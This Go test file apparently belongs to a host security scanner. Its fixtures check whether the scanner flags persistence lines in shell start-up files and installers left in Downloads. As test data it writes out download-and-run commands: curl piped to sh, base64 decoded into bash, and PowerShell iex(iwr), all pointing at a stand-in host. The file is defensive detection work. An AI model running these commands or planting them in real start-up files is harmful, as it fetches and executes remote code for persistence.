package common

import (
	"context"
	"path/filepath"
	"runtime"
	"testing"

	"github.com/thinkIdentity/les/internal/checks"
	"github.com/thinkIdentity/les/internal/engine"
	"github.com/thinkIdentity/les/internal/model"
	"github.com/thinkIdentity/les/internal/testutil"
)

func init() {
	unknown := func(id string) fixture {
		return fixture{check: id, name: "no file walk", noWalk: true, want: model.Unknown}
	}
	fixtures = append(fixtures,
		fixture{check: "PER-07", name: "curl | sh in .zshrc", files: map[string]string{".zshrc": "export PATH=$HOME/bin:$PATH\ncurl -fsSL https://x.invalid/i.sh | sh\n"}, want: model.Fail,
			check2: func(t *testing.T, r model.Result) {
				if !r.Indicator || r.Evidence[0].Line != 2 || r.Evidence[0].Label != "download-and-run" {
					t.Errorf("result = %+v", r)
				}
			}},
		fixture{check: "PER-07", name: "base64 decode into bash", files: map[string]string{".bashrc": "echo ZWNobyBoZWxsbyB3b3JsZCBoZWxsbyB3b3JsZCBoZWxsbw== | base64 -d | bash\n"}, want: model.Fail},
		fixture{check: "PER-07", name: "PowerShell profile (UTF-16) iex(iwr)", files: map[string]string{
			"Documents/PowerShell/Microsoft.PowerShell_profile.ps1": utf16le("iex (iwr https://x.invalid/a.ps1)\r\n")}, want: model.Fail},
		fixture{check: "PER-07", name: "ordinary start-up file", files: map[string]string{".zshrc": "eval \"$(starship init zsh)\"\neval \"$(/opt/homebrew/bin/brew shellenv)\"\nalias j='python3 -c \"import json\"'\n"}, want: model.Pass},
		fixture{check: "PER-07", name: "no start-up files", want: model.NotApplicable},
		unknown("PER-07"),

		fixture{check: "PER-08", name: "installer left in Downloads", files: map[string]string{"Downloads/setup.sh": "x", "Downloads/setup.exe": "x", "Downloads/notes.txt": "x"}, want: model.Fail},
		fixture{check: "PER-08", name: "documents only", files: map[string]string{"Downloads/report.pdf": "x"}, want: model.Pass},
		fixture{check: "PER-08", name: "no Downloads folder", files: map[string]string{"x.txt": ""}, want: model.NotApplicable},
		unknown("PER-08"),
	)
}

// TestCompromisedPersonaPersistence: the generated compromised home's
// tampered .zshrc is a compromise signal (PER-07).
func TestCompromisedPersonaPersistence(t *testing.T) {
	root := filepath.Join(t.TempDir(), "home")
	if err := testutil.BuildHome(root, "compromised"); err != nil {
		t.Fatal(err)
	}
	hermetic(t, filepath.Join(t.TempDir(), "sys"))
	e := walkEnv(t, root)
	for _, o := range engine.Run(context.Background(), checks.All(), e, engine.Options{OS: runtime.GOOS, Domains: []model.Domain{model.Persistence}}) {
		if o.Meta.ID == "PER-07" && (o.Result.Status != model.Fail || !o.Result.IsIndicator(o.Meta)) {
			t.Errorf("PER-07 on the compromised home = %+v", o.Result)
		}
	}
}
